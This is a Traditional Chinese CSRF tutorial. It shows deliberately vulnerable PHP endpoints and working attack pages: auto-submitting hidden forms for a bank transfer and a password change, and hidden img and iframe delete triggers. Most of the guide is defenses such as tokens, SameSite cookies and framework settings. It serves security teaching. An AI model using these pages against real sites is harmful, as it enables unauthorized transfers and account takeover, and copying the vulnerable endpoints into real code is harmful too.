# CSRF 跨站請求偽造實戰指南

> **版本**: v1.0  
> **最後更新**: 2026-07-26

## 📖 目錄

- [CSRF 核心原理](#csrf-核心原理)
- [實戰攻擊場景](#實戰攻擊場景)
- [防禦完整方案](#防禦完整方案)
- [CSRF vs XSS 差異](#csrf-vs-xss-差異)

---

## CSRF 核心原理

### 定義

> **CSRF (Cross-Site Request Forgery)**：攻擊者誘使已登入使用者在不知情的情況下，向目標網站發送偽造請求，利用使用者的身分執行未授權操作。

### 攻擊成功的三個條件

```
┌─────────────────────────────────────────────────┐
│         CSRF 攻擊必要條件                        │
├─────────────────────────────────────────────────┤
│                                                 │
│  ✅ 1. 受害者已登入目標網站                      │
│     (擁有有效的 Session/Cookie)                 │
│                                                 │
│  ✅ 2. 目標網站僅依賴 Cookie 進行身分驗證        │
│     (未檢查請求來源)                            │
│                                                 │
│  ✅ 3. 攻擊者能誘使受害者訪問惡意頁面            │
│     (釣魚郵件、惡意廣告等)                      │
│                                                 │
└─────────────────────────────────────────────────┘
```

---

## 實戰攻擊場景

### 🎯 場景 1：銀行轉帳 CSRF

#### 不安全的轉帳程式碼

```php
<?php
// transfer.php
session_start();

// ❌ 只檢查 Session，未驗證請求來源
if (!isset($_SESSION['user_id'])) {
    die('請先登入');
}

$to_account = $_POST['to_account'];
$amount = $_POST['amount'];

// 執行轉帳
$sql = "INSERT INTO transactions (from_user, to_user, amount) VALUES (?, ?, ?)";
$stmt->execute([$_SESSION['user_id'], $to_account, $amount]);

echo "轉帳成功！";
?>
```

#### 攻擊者製作的惡意頁面

```html
<!-- evil.html - 放在攻擊者網站 -->
<!DOCTYPE html>
<html>
<head>
    <title>免費贈送 iPhone！</title>
</head>
<body>
    <h1>恭喜中獎！</h1>
    <p>正在處理獎品...</p>
    
    <!-- 隱藏的惡意表單 -->
    <form id="csrf-form" action="https://bank.com/transfer.php" method="POST" style="display:none">
        <input name="to_account" value="attacker_account_123">
        <input name="amount" value="50000">
    </form>
    
    <script>
        // 自動提交表單
        document.getElementById('csrf-form').submit();
    </script>
</body>
</html>
```

#### 攻擊流程圖

```
受害者                  銀行網站              攻擊者網站
  │                       │                     │
  │ 1. 登入銀行           │                     │
  ├──────────────────────>│                     │
  │ Cookie: session=abc123│                     │
  │                       │                     │
  │ 2. 被誘騙點擊釣魚連結（如郵件、廣告）        │
  ├──────────────────────────────────────────>│
  │                       │                     │
  │ 3. 返回含惡意表單的 HTML                    │
  │<────────────────────────────────────────────┤
  │                       │                     │
  │ 4. 瀏覽器自動提交表單（附帶受害者 Cookie）   │
  ├──────────────────────>│                     │
  │ POST /transfer.php    │                     │
  │ Cookie: session=abc123│                     │
  │ to_account=attacker   │                     │
  │ amount=50000          │                     │
  │                       │                     │
  │                 5. 驗證 Cookie 通過，執行轉帳！
  │                       │                     │
  │ 6. 轉帳成功           │                     │
  │<──────────────────────┤                     │
  │                       │                     │
  │                       │  7. 攻擊者收到錢    │
  │                       │────────────────────>│
```

---

### 🎯 場景 2：一鍵式 CSRF（GET 請求）

#### 不安全的刪除功能

```php
<?php
// delete_post.php?id=123
session_start();

$post_id = $_GET['id'];

// ❌ 用 GET 請求執行刪除操作
$sql = "DELETE FROM posts WHERE id = ? AND user_id = ?";
$stmt->execute([$post_id, $_SESSION['user_id']]);

echo "文章已刪除";
?>
```

#### 攻擊方式

```html
<!-- 受害者只要瀏覽此頁面，文章就被刪除 -->

<!-- 方法 1: 隱藏圖片 -->
<img src="https://forum.com/delete_post.php?id=123" style="display:none">

<!-- 方法 2: 隱藏 iframe -->
<iframe src="https://forum.com/delete_post.php?id=123" style="width:0;height:0;border:0"></iframe>

<!-- 方法 3: 背景圖片 (CSS) -->
<div style="background:url('https://forum.com/delete_post.php?id=123')"></div>
```

---

### 🎯 場景 3：修改密碼 CSRF

#### 不安全的程式碼

```php
<?php
// change_password.php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $new_password = $_POST['new_password'];
    
    // ❌ 未驗證 CSRF Token
    $sql = "UPDATE users SET password = ? WHERE id = ?";
    $stmt->execute([password_hash($new_password, PASSWORD_DEFAULT), $_SESSION['user_id']]);
    
    echo "密碼修改成功";
}
?>
```

#### 攻擊者的惡意頁面

```html
<form action="https://target.com/change_password.php" method="POST" id="csrf">
    <input type="hidden" name="new_password" value="hacked123">
</form>
<script>
    document.getElementById('csrf').submit();
</script>
```

---

## 防禦完整方案

### 方法 1：CSRF Token（最推薦）

#### PHP 實作

```php
<?php
// === CSRF Token 類別 ===
class CSRFProtection {
    // 生成 Token
    public static function generateToken() {
        if (empty($_SESSION['csrf_token'])) {
            $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
        }
        return $_SESSION['csrf_token'];
    }
    
    // 驗證 Token
    public static function validateToken($token) {
        return isset($_SESSION['csrf_token']) && 
               hash_equals($_SESSION['csrf_token'], $token);
    }
    
    // 取得表單欄位
    public static function getTokenField() {
        $token = self::generateToken();
        return '<input type="hidden" name="csrf_token" value="' . 
               htmlspecialchars($token) . '">';
    }
    
    // 取得 meta 標籤（給 AJAX 用）
    public static function getTokenMeta() {
        $token = self::generateToken();
        return '<meta name="csrf-token" content="' . 
               htmlspecialchars($token) . '">';
    }
}

// === 使用範例 ===
session_start();
?>

<!-- 表單中加入 Token -->
<form action="transfer.php" method="POST">
    <?= CSRFProtection::getTokenField() ?>
    <input name="to_account" placeholder="收款帳號">
    <input name="amount" placeholder="金額">
    <button type="submit">確認轉帳</button>
</form>

<?php
// 處理請求時驗證
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!CSRFProtection::validateToken($_POST['csrf_token'] ?? '')) {
        http_response_code(403);
        die('CSRF Token 驗證失敗');
    }
    
    // 執行轉帳操作...
    echo "轉帳成功！";
}
?>
```

#### JavaScript (AJAX) 使用 Token

```javascript
// 方法 1: 從 meta 標籤讀取
const token = document.querySelector('meta[name="csrf-token"]').content;

fetch('/api/transfer', {
    method: 'POST',
    headers: {
        'Content-Type': 'application/json',
        'X-CSRF-Token': token
    },
    body: JSON.stringify({
        to_account: '123',
        amount: 1000
    })
});

// 方法 2: 從隱藏欄位讀取
const token = document.querySelector('input[name="csrf_token"]').value;

// 方法 3: Axios 自動帶入
axios.defaults.headers.common['X-CSRF-Token'] = token;
```

---

### 方法 2：SameSite Cookie

#### PHP 設定

```php
<?php
// PHP 7.3+
setcookie('session_id', $session_id, [
    'httponly' => true,
    'secure' => true,
    'samesite' => 'Strict'  // 或 'Lax'
]);

// PHP 7.2 及以下
setcookie('session_id', $session_id, time() + 3600, '/; SameSite=Strict', '', true, true);
?>
```

#### SameSite 屬性說明

| 模式 | 說明 | 何時發送 Cookie | 適用場景 |
|------|------|----------------|----------|
| **Strict** | 最嚴格 | 只有同站請求 | 敏感操作（銀行轉帳） |
| **Lax** | 寬鬆 | 同站 + 部分跨站導航 | 一般網站（預設值） |
| **None** | 無限制 | 所有請求（需 Secure） | 需跨站的場景 |

#### 實際行為對照表

| 請求類型 | Strict | Lax | None |
|---------|--------|-----|------|
| `<a href>` 點擊 | ❌ | ✅ | ✅ |
| `<form method="GET">` | ❌ | ✅ | ✅ |
| `<form method="POST">` | ❌ | ❌ | ✅ |
| `<img src>` | ❌ | ❌ | ✅ |
| `fetch()` 跨站 | ❌ | ❌ | ✅ |

---

### 方法 3：Double Submit Cookie

```php
<?php
session_start();

// === 生成 Token ===
if (empty($_SESSION['csrf_token'])) {
    $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
}

$csrf_token = $_SESSION['csrf_token'];

// 同時設定在 Cookie（允許 JS 讀取）
setcookie('csrf_token', $csrf_token, [
    'httponly' => false,  // 允許 JS 讀取
    'secure' => true,
    'samesite' => 'Strict'
]);
?>

<!-- 表單中也放 Token -->
<form method="POST">
    <input type="hidden" name="csrf_token" value="<?= $csrf_token ?>">
    <!-- 其他欄位 -->
</form>

<?php
// === 驗證：比對 Cookie 和 POST 參數 ===
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $cookie_token = $_COOKIE['csrf_token'] ?? '';
    $post_token = $_POST['csrf_token'] ?? '';
    
    if (!hash_equals($cookie_token, $post_token)) {
        die('CSRF 驗證失敗');
    }
    
    // 執行操作...
}
?>
```

---

### 方法 4：檢查 Referer Header（輔助防禦）

```php
<?php
// ⚠️ 僅作為輔助手段，不可單獨使用
function validateReferer() {
    $referer = $_SERVER['HTTP_REFERER'] ?? '';
    $expected_host = $_SERVER['HTTP_HOST'];
    
    // 檢查 Referer 是否來自本站
    if (!str_starts_with($referer, "https://$expected_host/")) {
        return false;
    }
    
    return true;
}

// 使用
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (!validateReferer()) {
        die('Invalid referer');
    }
    
    // 繼續其他驗證...
}

// 注意：Referer 可能被瀏覽器隱私設定移除，不應作為唯一防禦
?>
```

---

### 方法 5：自訂 Request Header（SPA 專用）

#### 前端設定

```javascript
// 所有 AJAX 請求都加上自訂 Header
fetch('/api/transfer', {
    method: 'POST',
    headers: {
        'Content-Type': 'application/json',
        'X-Requested-With': 'XMLHttpRequest',  // 自訂 Header
        'X-Custom-Header': 'MyApp'
    },
    body: JSON.stringify({ amount: 1000 })
});
```

#### 後端驗證

```php
<?php
// 檢查自訂 Header
if (!isset($_SERVER['HTTP_X_REQUESTED_WITH']) || 
    $_SERVER['HTTP_X_REQUESTED_WITH'] !== 'XMLHttpRequest') {
    http_response_code(403);
    die('Invalid request');
}

// CSRF 攻擊無法設定自訂 Header（受 CORS 限制）
?>
```

---

### 方法 6：驗證碼（高價值操作）

```php
<?php
// 對於敏感操作（如轉帳、刪除帳號），要求輸入驗證碼

// Google reCAPTCHA 範例
function verifyRecaptcha($response) {
    $secret = 'YOUR_SECRET_KEY';
    $verify = file_get_contents("https://www.google.com/recaptcha/api/siteverify?secret={$secret}&response={$response}");
    $result = json_decode($verify);
    return $result->success === true;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // 驗證 reCAPTCHA
    if (!verifyRecaptcha($_POST['g-recaptcha-response'])) {
        die('驗證碼錯誤');
    }
    
    // 驗證 CSRF Token
    if (!CSRFProtection::validateToken($_POST['csrf_token'])) {
        die('CSRF Token 錯誤');
    }
    
    // 執行轉帳...
}
?>
```

---

## CSRF vs XSS 差異

| 特性 | CSRF | XSS |
|------|------|-----|
| **中文名稱** | 跨站請求偽造 | 跨站腳本攻擊 |
| **攻擊目標** | 利用受害者身分執行操作 | 在受害者瀏覽器執行惡意腳本 |
| **攻擊位置** | 第三方網站 → 目標網站 | 目標網站內部 |
| **能否讀取回應** | ❌ 不能 | ✅ 能 |
| **能否竊取資料** | ❌ 不能（只能發送請求） | ✅ 能（Cookie、LocalStorage 等） |
| **HttpOnly Cookie** | ⚠️ 無效（仍會自動帶上） | ✅ 有效（JS 無法讀取） |
| **SameSite Cookie** | ✅ 有效 | ❌ 無效（同站腳本） |
| **CSRF Token** | ✅ 有效 | ⚠️ 無效（攻擊者可讀 Token） |
| **CSP** | ❌ 無效 | ✅ 有效 |
| **需要使用者互動** | ✅ 需要（點擊連結） | ⚠️ 不一定（Stored XSS 自動觸發） |

### 視覺化對比

```
CSRF 攻擊流程：
攻擊者網站 → 受害者瀏覽器 → 目標網站
（攻擊者無法讀取回應）

XSS 攻擊流程：
目標網站 → 受害者瀏覽器執行惡意腳本 → 攻擊者伺服器
（攻擊者可讀取所有資料）
```

---

## 防禦檢查清單

### ✅ 開發階段

- [ ] 所有修改資料的請求都使用 POST（禁止用 GET）
- [ ] 實作 CSRF Token 機制
- [ ] 設定 SameSite Cookie 屬性
- [ ] 敏感操作加上二次驗證（密碼、驗證碼）
- [ ] 使用現代框架的內建 CSRF 防護

### ✅ 測試階段

```bash
# 測試是否存在 CSRF 漏洞
curl -X POST https://target.com/transfer \
     -d "to_account=attacker&amount=1000" \
     --cookie "session=VALID_SESSION"

# 如果成功執行 → 有 CSRF 漏洞
# 如果返回 403/Token 錯誤 → 有防護
```

### ✅ 部署階段

- [ ] 檢查所有 Cookie 都設定 SameSite
- [ ] 驗證 HTTPS 已正確設定
- [ ] 檢查 WAF 規則是否啟用

---

## 框架內建防護

### Laravel (PHP)

```php
<!-- 自動產生 CSRF Token -->
<form method="POST" action="/transfer">
    @csrf
    <input name="amount">
</form>

// 或使用 Blade 指令
{{ csrf_field() }}

// API 路由預設不檢查 CSRF（使用 Token 認證）
```

### Django (Python)

```python
# settings.py 預設啟用 CSRF 中介層
MIDDLEWARE = [
    'django.middleware.csrf.CsrfViewMiddleware',
]

# 模板中使用
<form method="post">
    {% csrf_token %}
    <input name="amount">
</form>
```

### Express.js (Node.js)

```javascript
const csrf = require('csurf');
const csrfProtection = csrf({ cookie: true });

app.get('/form', csrfProtection, (req, res) => {
    res.render('form', { csrfToken: req.csrfToken() });
});

app.post('/transfer', csrfProtection, (req, res) => {
    // Token 自動驗證
    res.send('轉帳成功');
});
```

### Spring Boot (Java)

```java
// Spring Security 預設啟用 CSRF 防護
@Configuration
@EnableWebSecurity
public class SecurityConfig extends WebSecurityConfigurerAdapter {
    @Override
    protected void configure(HttpSecurity http) throws Exception {
        http.csrf().csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse());
    }
}
```

---

## 📚 參考資源

- [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [SameSite Cookie 說明](https://web.dev/samesite-cookies-explained/)
- [PortSwigger CSRF Labs](https://portswigger.net/web-security/csrf)

---

**返回**: [主筆記](../資安維運與漏洞總筆記.md) | [README](../README.md)
